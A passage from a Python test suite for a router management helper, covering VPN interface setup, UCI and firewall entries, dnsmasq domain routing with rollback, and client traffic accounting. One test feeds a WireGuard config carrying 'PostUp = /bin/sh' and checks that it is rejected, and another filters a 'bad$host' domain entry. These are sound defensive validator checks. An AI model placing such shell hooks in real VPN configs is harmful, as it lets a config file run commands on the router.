        self.assertIn('requires password', res_no_pw_pptp.stderr)
        res_no_pw_l2tp = self.run_helper(
            'iface-set', 'l2tp0', 'skip-reload',
            stdin='create=1\nproto=l2tp\nserver=203.0.113.10\nusername=bob\n',
            ok=False
        )
        self.assertIn('requires password', res_no_pw_l2tp.stderr)

        # Create valid PPTP and L2TP interfaces with uplink
        self.run_helper(
            'iface-set', 'pptp0', 'skip-reload',
            stdin='create=1\nproto=pptp\nserver=vpn.example.com\nusername=alice\npassword=s3cr3t\npppd_options=require-mppe-128\nuplink=wan\nauto_gre=1\nzone=wan\n'
        )
        self.run_helper(
            'iface-set', 'l2tp0', 'skip-reload',
            stdin='create=1\nproto=l2tp\nserver=203.0.113.10\nusername=bob\npassword=p4ss!\nuplink=wan\n'
        )
        uci = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(uci['network.pptp0.proto'], 'pptp')
        self.assertEqual(uci['network.pptp0.defaultroute'], '0')
        self.assertEqual(uci['network.pptp0.server'], 'vpn.example.com')
        self.assertEqual(uci['network.pptp0.username'], 'alice')
        self.assertEqual(uci['network.pptp0.password'], 's3cr3t')
        self.assertEqual(uci['network.pptp0.pppd_options'], 'require-mppe-128')
        self.assertEqual(uci['network.pptp0.interface'], 'wan')
        self.assertEqual(uci['network.pptp0.pilot_uplink'], 'wan')
        self.assertEqual(uci['firewall.pilot_gre_pptp0'], 'rule')
        self.assertEqual(uci['firewall.pilot_gre_pptp0.proto'], 'gre')
        self.assertEqual(uci['firewall.pilot_gre_pptp0.src'], 'wan')
        self.assertEqual(uci['firewall.pilot_gre_pptp0.target'], 'ACCEPT')
        self.assertEqual(uci['network.l2tp0.proto'], 'l2tp')
        self.assertEqual(uci['network.l2tp0.defaultroute'], '0')
        self.assertEqual(uci['network.l2tp0.server'], '203.0.113.10')
        self.assertEqual(uci['network.l2tp0.username'], 'bob')
        self.assertEqual(uci['network.l2tp0.pilot_uplink'], 'wan')
        self.assertEqual(uci['network.pilot_uplink_l2tp0'], 'route')
        self.assertEqual(uci['network.pilot_uplink_l2tp0.interface'], 'wan')
        self.assertEqual(uci['network.pilot_uplink_l2tp0.target'], '203.0.113.10/32')
        self.assertEqual(uci['network.pilot_uplink_l2tp0.table'], '201')
        self.assertEqual(uci['network.pilot_uplink_rule_l2tp0'], 'rule')
        self.assertEqual(uci['network.pilot_uplink_rule_l2tp0.dest'], '203.0.113.10/32')
        self.assertEqual(uci['network.pilot_uplink_rule_l2tp0.lookup'], '201')
        self.assertEqual(uci['network.pilot_uplink_rule_l2tp0.priority'], '50')

        # Switching to optional MPPE clears pppd_options; auto_gre=0 removes GRE rule; clearing l2tp0 uplink removes route
        self.run_helper(
            'iface-set', 'pptp0', 'skip-reload',
            stdin='pppd_options=\nauto_gre=0\n'
        )
        self.run_helper(
            'iface-set', 'l2tp0', 'skip-reload',
            stdin='uplink=\n'
        )
        uci_after_opt = json.loads((self.root / 'uci.json').read_text())
        self.assertNotIn('network.pptp0.pppd_options', uci_after_opt)
        self.assertNotIn('firewall.pilot_gre_pptp0', uci_after_opt)
        self.assertNotIn('network.l2tp0.pilot_uplink', uci_after_opt)
        self.assertNotIn('network.pilot_uplink_l2tp0', uci_after_opt)

        # Re-enable auto_gre and uplink on l2tp0; test PPTP route with gateway-less uplink and with gateway uplink
        self.run_helper('iface-set', 'pptp0', 'skip-reload', stdin='auto_gre=1\nserver=10.64.0.1\nuplink=wan_nogw\n')
        uci_pptp_nogw = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(uci_pptp_nogw['network.pilot_uplink_pptp0'], 'route')
        self.assertEqual(uci_pptp_nogw['network.pilot_uplink_pptp0.interface'], 'wan_nogw')
        self.assertEqual(uci_pptp_nogw['network.pilot_uplink_pptp0.target'], '10.64.0.1/32')
        self.assertNotIn('network.pilot_uplink_pptp0.gateway', uci_pptp_nogw)

        uci_pptp_nogw['network.wan_gw'] = 'interface'
        uci_pptp_nogw['network.wan_gw.proto'] = 'static'
        uci_pptp_nogw['network.wan_gw.gateway'] = '192.0.2.1'
        (self.root / 'uci.json').write_text(json.dumps(uci_pptp_nogw))
        self.run_helper('iface-set', 'pptp0', 'skip-reload', stdin='uplink=wan_gw\n')
        uci_pptp_gw = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(uci_pptp_gw['network.pilot_uplink_pptp0.gateway'], '192.0.2.1')

        # Existing pptp/l2tp without defaultroute gets defaultroute=0 on save
        db_exist = json.loads((self.root / 'uci.json').read_text())
        db_exist['network.legacy_pptp'] = 'interface'
        db_exist['network.legacy_pptp.proto'] = 'pptp'
        db_exist['network.legacy_pptp.server'] = '10.64.0.1'
        db_exist['network.legacy_pptp.username'] = 'u'
        (self.root / 'uci.json').write_text(json.dumps(db_exist))
        self.run_helper('iface-set', 'legacy_pptp', 'skip-reload', stdin='server=10.64.0.2\n')
        uci_legacy = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(uci_legacy['network.legacy_pptp.defaultroute'], '0')

        self.run_helper('iface-set', 'l2tp0', 'skip-reload', stdin='uplink=wan\n')
        self.run_helper('iface-delete', 'pptp0')
        self.run_helper('iface-delete', 'l2tp0')
        uci_after_del = json.loads((self.root / 'uci.json').read_text())
        self.assertNotIn('firewall.pilot_gre_pptp0', uci_after_del)
        self.assertNotIn('firewall.pilot_gre_pptp0.proto', uci_after_del)
        self.assertNotIn('network.pilot_uplink_pptp0', uci_after_del)
        self.assertNotIn('network.pilot_uplink_rule_pptp0', uci_after_del)
        self.assertNotIn('network.pilot_uplink_l2tp0', uci_after_del)
        self.assertNotIn('network.pilot_uplink_rule_l2tp0', uci_after_del)
        self.assertNotIn('network.pilot_uplink_l2tp0.target', uci_after_del)

    def test_pptp_uplink_nslookup_handles_old_and_new_busybox_formats(self):
        nslookup = self.bin / 'nslookup'
        # Old BusyBox format: server IP on Address 1 before Name:, answer on Address 1 after Name:
        nslookup.write_text(
            '#!/bin/sh\n'
            'printf "Server:    127.0.0.1\\nAddress 1: 127.0.0.1 localhost\\n\\nName:      vpn.example.com\\nAddress 1: 203.0.113.55 vpn.example.com\\n"\n'
        )
        nslookup.chmod(0o755)
        self.run_helper(
            'iface-set', 'pptp_old', 'skip-reload',
            stdin='create=1\nproto=pptp\nserver=vpn.example.com\nusername=u\npassword=p\nuplink=wan\n'
        )
        uci_old = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(uci_old['network.pilot_uplink_pptp_old.target'], '203.0.113.55/32')

        # New BusyBox format: plain server Address before Non-authoritative answer + AAAA before A
        nslookup.write_text(
            '#!/bin/sh\n'
            'printf "Server:\\t192.168.1.1\\nAddress:\\t192.168.1.1\\n\\nNon-authoritative answer:\\nName:\\tvpn2.example.com\\nAddress: 2001:db8::1\\nAddress: 198.51.100.77\\n"\n'
        )
        nslookup.chmod(0o755)
        self.run_helper(
            'iface-set', 'pptp_new', 'skip-reload',
            stdin='create=1\nproto=pptp\nserver=vpn2.example.com\nusername=u\npassword=p\nuplink=wan\n'
        )
        uci_new = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(uci_new['network.pilot_uplink_pptp_new.target'], '198.51.100.77/32')

    def test_set_domains_persists_and_deletes_rule_sources_with_legacy_compat(self):
        (self.router / 'dns.conf').write_text('RU_DNS="192.168.1.1"\nGLOBAL_DNS="10.2.0.1"\n')
        res = self.run_helper(
            'set-domains',
            stdin=(
                'direct=ya.ru\n'
                'vpn=youtube.com\n'
                'vpn=192.0.2.0/24\n'
                'sources_managed=1\n'
                'source_meta=vpn_a1|vpn|file|my list.json|1700000100\n'
                'source_entry=vpn_a1|youtube.com\n'
                'source_entry=vpn_a1|192.0.2.0/24\n'
                'source_entry=vpn_a1|bad$host\n'
            )
        )
        self.assertIn('ok', res.stdout)
        src_file = self.router / 'rule-sources' / 'vpn_a1.src'
        self.assertTrue(src_file.exists())

        out = self.run_helper('domains').stdout.splitlines()
        self.assertIn('source_meta:vpn_a1|vpn|file|my list.json|1700000100', out)
        self.assertIn('source_entry:vpn_a1|youtube.com', out)
        self.assertIn('source_entry:vpn_a1|192.0.2.0/24', out)
        self.assertFalse(any('bad$host' in line for line in out))

        # Legacy callers without sources_managed=1 preserve existing rule-sources
        self.run_helper('set-domains', stdin='direct=ya.ru\nvpn=youtube.com\n')
        self.assertTrue(src_file.exists())

        # Empty sources_managed=1 clears stored source files cleanly
        self.run_helper('set-domains', stdin='direct=ya.ru\nsources_managed=1\n')
        self.assertFalse(src_file.exists())
        out_after = self.run_helper('domains').stdout.splitlines()
        self.assertFalse(any(line.startswith('source_') for line in out_after))

    def test_set_domains_chunks_3000_domains_under_1000_chars_and_roundtrips(self):
        (self.router / 'dns.conf').write_text('RU_DNS="192.168.1.1"\nGLOBAL_DNS="10.2.0.1"\n')
        direct_domains = [f'direct-site-{i}.example.org' for i in range(1500)]
        vpn_domains = [f'vpn-site-{i}.example.net' for i in range(1500)]
        lines = (
            [f'direct={d}' for d in direct_domains]
            + [f'vpn={d}' for d in vpn_domains]
            + ['sources_managed=1', 'source_meta=dir_1|direct|file|big-list.json|1700000200']
            + [f'source_entry=dir_1|{d}' for d in direct_domains]
        )
        res = self.run_helper('set-domains', stdin='\n'.join(lines) + '\n')
        self.assertIn('ok', res.stdout)
        self.assertIn('sources_saved=1', res.stdout)

        for fname in ('user-direct.conf', 'user-vpn.conf'):
            conf_lines = (self.root / 'dnsmasq.d' / fname).read_text().splitlines()
            self.assertTrue(any(line.startswith('nftset=/') for line in conf_lines), fname)
            self.assertTrue(any(line.startswith('server=/') for line in conf_lines), fname)
            for idx, line in enumerate(conf_lines):
                self.assertLess(len(line), 1000, f'{fname} line {idx} len={len(line)}')

        out = set(self.run_helper('domains').stdout.splitlines())
        for d in direct_domains[:10] + direct_domains[-10:]:
            self.assertIn(f'direct:{d}', out)
        for d in vpn_domains[:10] + vpn_domains[-10:]:
            self.assertIn(f'vpn:{d}', out)

        # Updating resolvers via set-dns must rewrite all chunked server=/ lines cleanly.
        self.run_helper('set-dns', stdin='ru=77.88.8.8\nglobal=1.1.1.1\n')
        for line in (self.root / 'dnsmasq.d' / 'user-direct.conf').read_text().splitlines():
            if line.startswith('server=/'):
                self.assertTrue(line.endswith('/77.88.8.8'), line)

    def test_set_domains_restores_previous_configs_when_dnsmasq_test_or_process_fails(self):
        (self.router / 'dns.conf').write_text('RU_DNS="192.168.1.1"\nGLOBAL_DNS="10.2.0.1"\n')
        self.run_helper(
            'set-domains',
            stdin='direct=kept.ru\nvpn=kept-vpn.org\nsources_managed=1\nsource_meta=s1|direct|file|orig.txt|1700000000\nsource_entry=s1|kept.ru\n'
        )
        orig_direct = (self.root / 'dnsmasq.d' / 'user-direct.conf').read_text()
        orig_src = (self.router / 'rule-sources' / 's1.src').read_text()

        # 1. Failed dnsmasq --test restores previous configs and exits non-zero.
        self.env['DNSMASQ_TEST_FAIL'] = '1'
        res_test_fail = self.run_helper('set-domains', stdin='direct=broken.ru\nsources_managed=1\n', ok=False)
        self.env.pop('DNSMASQ_TEST_FAIL', None)
        self.assertIn('dnsmasq config check failed', res_test_fail.stderr)
        self.assertEqual((self.root / 'dnsmasq.d' / 'user-direct.conf').read_text(), orig_direct)
        self.assertEqual((self.router / 'rule-sources' / 's1.src').read_text(), orig_src)

        # 2. dnsmasq not running after restart restores previous configs and exits non-zero.
        self.env['DNSMASQ_DEAD'] = '1'
        res_dead = self.run_helper('set-domains', stdin='direct=other.ru\nsources_managed=1\n', ok=False)
        self.env.pop('DNSMASQ_DEAD', None)
        self.assertIn('dnsmasq is not running', res_dead.stderr)
        self.assertEqual((self.root / 'dnsmasq.d' / 'user-direct.conf').read_text(), orig_direct)
        self.assertEqual((self.router / 'rule-sources' / 's1.src').read_text(), orig_src)

        # 3. Safe Apply (`safe-arm 60 rules` + `safe-rollback`) restores rules & sources.
        self.run_helper('safe-arm', '60', 'rules', stdin='Rules test\n')
        self.run_helper('set-domains', stdin='direct=temporary.ru\nsources_managed=1\n')
        self.assertFalse((self.router / 'rule-sources' / 's1.src').exists())
        rb = self.run_helper('safe-rollback')
        self.assertIn('rolled_back=', rb.stdout)
        self.assertEqual((self.root / 'dnsmasq.d' / 'user-direct.conf').read_text(), orig_direct)
        self.assertEqual((self.router / 'rule-sources' / 's1.src').read_text(), orig_src)

    def test_iface_delete_removes_peer_sections_and_list_vpns_ignores_orphan_peers(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.lan': 'interface',
            'network.lan.proto': 'static',
            'network.lan.device': 'br-lan',
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.device': 'eth1',
            'network.awg1': 'interface',
            'network.awg1.proto': 'amneziawg',
            'network.awg1.private_key': 'priv1',
            'network.awg1_peer': 'amneziawg_awg1',
            'network.awg1_peer.public_key': 'pub1',
            'network.ghost_peer': 'amneziawg_ghost',
            'network.ghost_peer.public_key': 'pubghost',
            'firewall.@zone[0].name': 'lan',
            'firewall.@zone[0].network': ['lan'],
            'firewall.@zone[1].name': 'wan',
            'firewall.@zone[1].network': ['wan', 'awg1'],
            'firewall.@zone[1].device': ['eth1', 'awg1'],
        }))

        # Orphan ghost_peer must NOT show up as a phantom vpn.
        st_before = self.run_helper('status').stdout
        self.assertIn('awg1', st_before)
        self.assertNotIn('ghost', st_before)
        iface_before = json.loads(self.run_helper('iface-list').stdout)
        self.assertFalse(any(row['name'] == 'ghost' for row in iface_before))

        res_del = self.run_helper('iface-delete', 'awg1')
        self.assertIn('ok', res_del.stdout)

        db = json.loads((self.root / 'uci.json').read_text())
        self.assertFalse(any(k.startswith('network.awg1') for k in db), db)
        self.assertNotIn('awg1', db.get('firewall.@zone[1].network', []))
        self.assertNotIn('awg1', db.get('firewall.@zone[1].device', []))
        self.assertIn('eth1', db.get('firewall.@zone[1].device', []))

        st_after = self.run_helper('status').stdout
        self.assertNotIn('awg1', st_after)
        self.assertNotIn('ghost', st_after)

    def test_apply_key_rollback_on_new_interface_failure(self):
        conf = self.config()
        self.env['IFUP_FAIL'] = '1'
        res = self.run_helper('apply-key', 'awg2', str(conf), ok=False)
        self.env.pop('IFUP_FAIL', None)
        self.assertIn('ifup awg2 failed', res.stderr)
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertFalse(any(k.startswith('network.awg2') for k in db), db)

    def test_parse_awg_matches_swift_extended_formats(self):
        priv = 'aGVsbG9wcml2YXRla2V5MTIzNDU2Nzg5MDEyMzQ1Njc4OTAxMjM='
        pub = 'aGVsbG9wdWJsaWNrZXkxMjM0NTY3ODkwMTIzNDU2Nzg5MDEyMzQ='
        conf_text = (
            '\ufeff[Interface]\r\n'
            '# Кириллический комментарий Ф Ш Ю Ѡ\r\n'
            f'PrivateKey = {priv}\r\n'
            'Address = 10.10.0.2/32\r\n'
            'Address = fd00::2/128\r\n'
            'Jc = 4\r\n'
            'I1 =\r\n'
            'I2 = <c> <t>\r\n'
            '[Peer]\r\n'
            f'PublicKey = {pub}\r\n'
            'Endpoint = [2001:db8::1]:51820\r\n'
        )
        # Test UTF-8 BOM, UTF-16LE, UTF-16BE
        for idx, data in enumerate([
            conf_text.encode('utf-8'),
            conf_text.encode('utf-16-le'),
            conf_text.encode('utf-16-be'),
        ]):
            if idx == 1:
                data = b'\xff\xfe' + data
            elif idx == 2:
                data = b'\xfe\xff' + data
            p = self.router / 'secrets' / f'ext_{idx}.conf'
            p.write_bytes(data)
            res = self.run_helper('apply-key', 'awg0', str(p))
            self.assertIn('endpoint=[2001:db8::1]:51820', res.stdout)
            self.assertIn('address=10.10.0.2/32, fd00::2/128', res.stdout)
            db = json.loads((self.root / 'uci.json').read_text())
            self.assertEqual(db.get('network.awg0_peer.endpoint_host'), '2001:db8::1')
            self.assertNotIn('network.awg0.awg_i1', db)
            self.assertEqual(db.get('network.awg0.awg_i2'), '<c> <t>')
            exported = self.run_helper('export-key', 'awg0', f'exp_{idx}')
            self.assertIn('Endpoint = [2001:db8::1]:51820', (self.router / 'secrets' / exported.stdout.strip()).read_text())

        # Loopback IPv6 endpoint and PostUp must remain rejected
        for bad_line in ('Endpoint = [::1]:443', 'PostUp = /bin/sh'):
            bp = self.router / 'secrets' / 'bad_ext.conf'
            bp.write_text(
                f'PrivateKey = {priv}\nPublicKey = {pub}\nAddress = 10.0.0.2/32\nJc = 4\n'
                + ('Endpoint = vpn.example:443\n' if 'PostUp' in bad_line else '')
                + bad_line + '\n'
            )
            self.run_helper('apply-key', 'awg0', str(bp), ok=False)

    def _install_fake_ubus(self, status_map=None, fail_events=False):
        ubus = self.bin / 'ubus'
        status_json = json.dumps(status_map or {})
        ubus.write_text(
            "#!/usr/bin/env python3\n"
            "import json, os, pathlib, sys\n"
            "root = pathlib.Path(os.environ['FIXTURE_ROOT'])\n"
            "args = sys.argv[1:]\n"
            "with open(root / 'ubus-log.jsonl', 'a') as f:\n"
            "    f.write(json.dumps(args) + '\\n')\n"
            f"status_map = json.loads({status_json!r})\n"
            f"fail_events = {bool(fail_events)!r}\n"
            "if args[:3] == ['call', 'service', 'event']:\n"
            "    if fail_events:\n"
            "        sys.stderr.write('ubus event failed\\n')\n"
            "        sys.exit(1)\n"
            "    sys.exit(0)\n"
            "if args[:3] == ['call', 'network.interface', 'dump']:\n"
            "    print(json.dumps({'interface': [{'interface': k, **v} for k, v in status_map.items()]}))\n"
            "    sys.exit(0)\n"
            "if len(args) >= 3 and args[0] == 'call' and args[1].startswith('network.interface.') and args[2] == 'status':\n"
            "    iface = args[1][len('network.interface.'):]\n"
            "    if iface in status_map:\n"
            "        print(json.dumps(status_map[iface]))\n"
            "        sys.exit(0)\n"
            "    sys.exit(4)\n"
            "sys.exit(0)\n"
        )
        ubus.chmod(0o755)
        (self.root / 'ubus-log.jsonl').unlink(missing_ok=True)

    def test_iface_set_emits_ubus_config_change_and_fails_on_ubus_error(self):
        self.assertNotIn('start-stop-daemon', self.helper.read_text())
        self._install_fake_ubus()
        (self.root / 'uci.json').write_text(json.dumps({
            'network.guest': 'interface',
            'network.guest.proto': 'static',
            'network.guest.ipaddr': '192.168.50.1',
            'network.guest.netmask': '255.255.255.0',
        }))
        res = self.run_helper('iface-set', 'guest', stdin='proto=static\nipaddr=192.168.50.2\nnetmask=255.255.255.0\n')
        self.assertEqual(res.stdout.strip(), 'ok')
        calls = [json.loads(l) for l in (self.root / 'ubus-log.jsonl').read_text().splitlines() if l.strip()]
        self.assertIn(['call', 'service', 'event', '{"type":"config.change","data":{"package":"network"}}'], calls)
        self.assertIn(['call', 'service', 'event', '{"type":"config.change","data":{"package":"firewall"}}'], calls)

        # If ubus event fails, iface-set must exit non-zero (never silently succeed)
        self._install_fake_ubus(fail_events=True)
        bad = self.run_helper('iface-set', 'guest', stdin='proto=static\nipaddr=192.168.50.3\nnetmask=255.255.255.0\n', ok=False)
        self.assertNotEqual(bad.returncode, 0)

    def test_safe_rollback_emits_ubus_config_change_for_network_and_firewall(self):
        self._install_fake_ubus()
        net_cfg = self.root / 'config' / 'network'
        fw_cfg = self.root / 'config' / 'firewall'
        net_cfg.write_text('original-network\n')
        fw_cfg.write_text('original-firewall\n')
        self.run_helper('safe-arm', '60', 'network', 'firewall', stdin='Interface edit\n')
        net_cfg.write_text('mutated-network\n')
        fw_cfg.write_text('mutated-firewall\n')
        (self.root / 'ubus-log.jsonl').unlink(missing_ok=True)
        rb = self.run_helper('safe-rollback', 'app')
        self.assertIn('rolled_back=', rb.stdout)
        self.assertEqual(net_cfg.read_text(), 'original-network\n')
        self.assertEqual(fw_cfg.read_text(), 'original-firewall\n')
        calls = [json.loads(l) for l in (self.root / 'ubus-log.jsonl').read_text().splitlines() if l.strip()]
        self.assertIn(['call', 'service', 'event', '{"type":"config.change","data":{"package":"network"}}'], calls)
        self.assertIn(['call', 'service', 'event', '{"type":"config.change","data":{"package":"firewall"}}'], calls)

    def test_safe_arm_refuses_when_rpcd_snapshot_exists(self):
        rpcd_snap = self.root / 'rpcd-snapshot-files'
        rpcd_snap.mkdir(parents=True, exist_ok=True)
        self.env['PILOT_RPCD_SNAPSHOT_DIR'] = str(rpcd_snap)
        res = self.run_helper('safe-arm', '60', 'network', stdin='Edit\n', ok=False)
        self.assertNotEqual(res.returncode, 0)
        self.assertIn('LuCI rollback is pending', res.stderr)
        self.assertFalse((self.root / 'tmp' / 'pilot-safe').exists())

    def test_iface_delete_removes_anonymous_amneziawg_and_wireguard_peers(self):
        self._install_fake_ubus()
        (self.root / 'uci.json').write_text(json.dumps({
            'network.awg3': 'interface',
            'network.awg3.proto': 'amneziawg',
            'network.cfg05a': 'amneziawg_awg3',
            'network.cfg05a.public_key': 'pubA',
            'network.cfg05b': 'amneziawg_awg3',
            'network.cfg05b.public_key': 'pubB',
            'network.wg2': 'interface',
            'network.wg2.proto': 'wireguard',
            'network.cfg06a': 'wireguard_wg2',
            'network.cfg06a.public_key': 'pubW',
            'network.lan': 'interface',
            'network.lan.proto': 'static',
        }))
        self.run_helper('iface-delete', 'awg3')
        self.run_helper('iface-delete', 'wg2')
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertNotIn('network.awg3', db)
        self.assertNotIn('network.cfg05a', db)
        self.assertNotIn('network.cfg05b', db)
        self.assertNotIn('network.wg2', db)
        self.assertNotIn('network.cfg06a', db)
        self.assertIn('network.lan', db)

    def test_iface_live_reports_netifd_status_via_ubus(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.guest': 'interface',
            'network.guest.proto': 'static',
            'network.guest.ipaddr': '192.168.50.1',
            'network.guest.netmask': '255.255.255.0',
        }))
        self._install_fake_ubus(status_map={
            'guest': {'up': True, 'l3_device': 'eth2', 'proto': 'static'}
        })
        res_up = self.run_helper('iface-live', 'guest')
        self.assertIn('netifd_present=1', res_up.stdout)
        self.assertIn('netifd_up=1', res_up.stdout)
        self.assertIn('netifd_device=eth2', res_up.stdout)

        self._install_fake_ubus(status_map={})
        res_missing = self.run_helper('iface-live', 'guest')
        self.assertIn('netifd_present=0', res_missing.stdout)
        self.assertIn('netifd_up=0', res_missing.stdout)

    def test_part_a1_post_1e10ae8e_migration_schema2_without_v2_snaps_rebases_without_double_flip(self):
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        usage_dir = self.router / 'client-usage'
        usage_dir.mkdir(parents=True, exist_ok=True)
        # Simulate router upgraded from 1e10ae8e: schema.ver=2 is already set and daily/monthly
        # are already flipped (client download=9000, upload=1000) WITHOUT #v2 headers, while snaps.tsv
        # has no #v2 header (legacy un-tagged snap counters from before migration).
        (usage_dir / 'schema.ver').write_text('2\n')
        (usage_dir / 'daily.tsv').write_text("20261022\taa:bb:cc:dd:ee:ff\t8000\t2000\n20261023\taa:bb:cc:dd:ee:ff\t9000\t1000\n")
        (usage_dir / 'monthly.tsv').write_text("202610\taa:bb:cc:dd:ee:ff\t198.51.100.25\t17000\t3000\n")
        (usage_dir / 'snaps.tsv').write_text("aa:bb:cc:dd:ee:ff\t1000\t5000\t0\t0\n")
        (self.root / 'iw_station_dump.txt').write_text(
            "Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 1500\n\ttx bytes: 7000\n"
        )

        # Remove schema.ver temporarily to ensure helper only writes schema.ver=2 AFTER snaps.tsv gets #v2,
        # OR verify when schema.ver=2 is already present without #v2 snaps it rebases with 0 delta cleanly.
        out1 = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff').stdout)
        self.assertEqual(out1['rx_total'], 9000, 'daily.tsv must NOT be double-flipped when schema.ver==2')
        self.assertEqual(out1['tx_total'], 1000, 'daily.tsv tx must NOT be double-flipped')
        self.assertTrue((usage_dir / 'snaps.tsv').read_text().startswith('#v2\n'))
        self.assertEqual((usage_dir / 'schema.ver').read_text().strip(), '2')
        m_oct = next(m for m in out1['monthly'] if m['month'] == '202610')
        self.assertEqual(m_oct['rx_total'], 17000)
        self.assertEqual(m_oct['tx_total'], 3000)

        # Next tick accumulates cleanly (+2000 download, +500 upload)
        (self.root / 'iw_station_dump.txt').write_text(
            "Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 2000\n\ttx bytes: 9000\n"
        )
        out2 = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff').stdout)
        self.assertEqual(out2['rx_total'], 11000)
        self.assertEqual(out2['tx_total'], 1500)

    def test_part_a2_wired_port_live_mac_evicts_idle_mac_permanently(self):
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        hdr = "port no\tmac addr\t\tis local?\tageing timer\n"
        leases = self.root / 'dhcp.leases'
        leases.write_text(
            "1700000000 11:22:33:44:55:66 198.51.100.10 client-a *\n"
            "1700000000 22:33:44:55:66:77 198.51.100.11 client-b *\n"
        )
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        self._setup_bridge_port('lan2', 2, rx_bytes=10_000, tx_bytes=50_000)
        (self.root / 'brctl_showmacs.txt').write_text(hdr + "  2\t11:22:33:44:55:66\tno\t\t   0.10\n")
        self.run_helper('client-usage', '11:22:33:44:55:66')

        # client-b is plugged into lan2 while client-a disappeared -> live client-b evicts idle client-a
        (self.root / 'brctl_showmacs.txt').write_text(hdr + "  2\t22:33:44:55:66:77\tno\t\t   0.05\n")
        self._setup_bridge_port('lan2', 2, rx_bytes=12_000, tx_bytes=58_000)
        b1 = json.loads(self.run_helper('client-usage', '22:33:44:55:66:77').stdout)
        self.assertEqual(b1['rx_total'], 0)
        self.assertEqual(b1['tx_total'], 0)

        # Tick 2: client-b accumulates its own delta and flushes to flash; client-a does NOT reclaim lan2
        self._setup_bridge_port('lan2', 2, rx_bytes=13_000, tx_bytes=63_000)
        b2 = json.loads(self.run_helper('client-usage', '22:33:44:55:66:77', 'force').stdout)
        self.assertEqual(b2['rx_total'], 5000)
        self.assertEqual(b2['tx_total'], 1000)
        ports_txt = (self.router / 'client-usage' / 'ports.tsv').read_text()
        self.assertIn('lan2\t22:33:44:55:66:77\t', ports_txt)
        self.assertNotIn('11:22:33:44:55:66', ports_txt)

        (self.root / 'brctl_showmacs.txt').write_text(hdr)
        self.run_helper('stats')
        self.env['TEST_NOW'] = '2026-10-23T12:01:05+00:00'
        a_idle = json.loads(self.run_helper('client-usage', '11:22:33:44:55:66', 'force').stdout)
        self.assertEqual(a_idle['rx_total'], 0)
        ports_after = (self.router / 'client-usage' / 'ports.tsv').read_text()
        self.assertIn('lan2\t22:33:44:55:66:77\t', ports_after)

    def test_part_b_netdev_flowtable_devices_priority_and_rebuild_on_change(self):
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        self.env['PILOT_NFT_STATEFUL'] = '1'
        self.env['PILOT_KERNEL_RELEASE'] = '6.6.15'
        self.env['PILOT_FT_FLOW'] = '0'
        (self.root / 'uci.json').write_text(json.dumps({
            'firewall.@defaults[0]': 'defaults',
            'firewall.@defaults[0].flow_offloading': '1',
            'firewall.@defaults[0].flow_offloading_hw': '0',
        }))
        (self.root / 'nft_flowtables.txt').write_text(
            'table inet fw4 {\n\tflowtable ft {\n\t\thook ingress priority 0\n\t\tdevices = { "br-lan", "phy1-ap0", "wan" }\n\t}\n}\n'
        )
        leases = self.root / 'dhcp.leases'
        leases.write_text('1700000000 33:44:55:66:77:88 198.51.100.30 tv *\n')
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        shutil.rmtree(self.root / 'sys-net' / 'phy0-ap0', ignore_errors=True)
        (self.root / 'iw_station_dump.txt').write_text('')

        # stats must NEVER create nft rules or call nft list
        self.run_helper('stats')
        self.assertEqual(self.logged_commands('nft'), [])

        # usage mode initializes table/chains/rules using single awk rule check
        self.run_helper('client-usage', '33:44:55:66:77:88')
        st = json.loads((self.root / 'nft_pilot_usage.json').read_text())
        self.assertTrue(st['exists'])
        specs = ' '.join(st['chains'].values())
        self.assertIn('priority -160', specs)
        self.assertIn('"br-lan"', specs)
        self.assertIn('"phy1-ap0"', specs)
        self.assertNotIn('"wan"', specs)

        # Flowtable device list changes (adds lan4): after 300s sync cadence, usage rebuilds chains
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        (self.root / 'nft_flowtables.txt').write_text(
            'table inet fw4 {\n\tflowtable ft {\n\t\thook ingress priority 0\n\t\tdevices = { "br-lan", "lan4", "wan" }\n\t}\n}\n'
        )
        self.env['TEST_NOW'] = '2026-10-23T12:05:05+00:00'
        self.run_helper('client-usage', '33:44:55:66:77:88')
        nft_cmds = self.logged_commands('nft')
        self.assertTrue(any(c[:4] == ['delete', 'table', 'netdev', 'pilot_usage'] for c in nft_cmds))
        st2 = json.loads((self.root / 'nft_pilot_usage.json').read_text())
        specs2 = ' '.join(st2['chains'].values())
        self.assertIn('"lan4"', specs2)
        self.assertNotIn('"phy1-ap0"', specs2)

    def test_part_b_kernel_below_516_or_egress_fail_falls_back_silently_to_conntrack(self):
        leases = self.root / 'dhcp.leases'
        leases.write_text('1700000000 33:44:55:66:77:88 198.51.100.30 tv *\n')
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        shutil.rmtree(self.root / 'sys-net' / 'phy0-ap0', ignore_errors=True)
        (self.root / 'iw_station_dump.txt').write_text('')
        ct_acct = self.root / 'ct_acct'
        ct_acct.write_text('1\n')
        self.env['PILOT_CT_ACCT_FILE'] = str(ct_acct)
        (self.root / 'ip-neigh').write_text('198.51.100.30 dev br-lan lladdr 33:44:55:66:77:88 REACHABLE\n')
        (self.root / 'conntrack.txt').write_text(
            'ipv4     2 tcp      6 100 ESTABLISHED src=198.51.100.30 dst=93.184.216.34 sport=50000 dport=443 packets=1 bytes=500 src=93.184.216.34 dst=203.0.113.2 sport=443 dport=50000 packets=2 bytes=2000 [ASSURED] mark=0 id=101\n'
        )

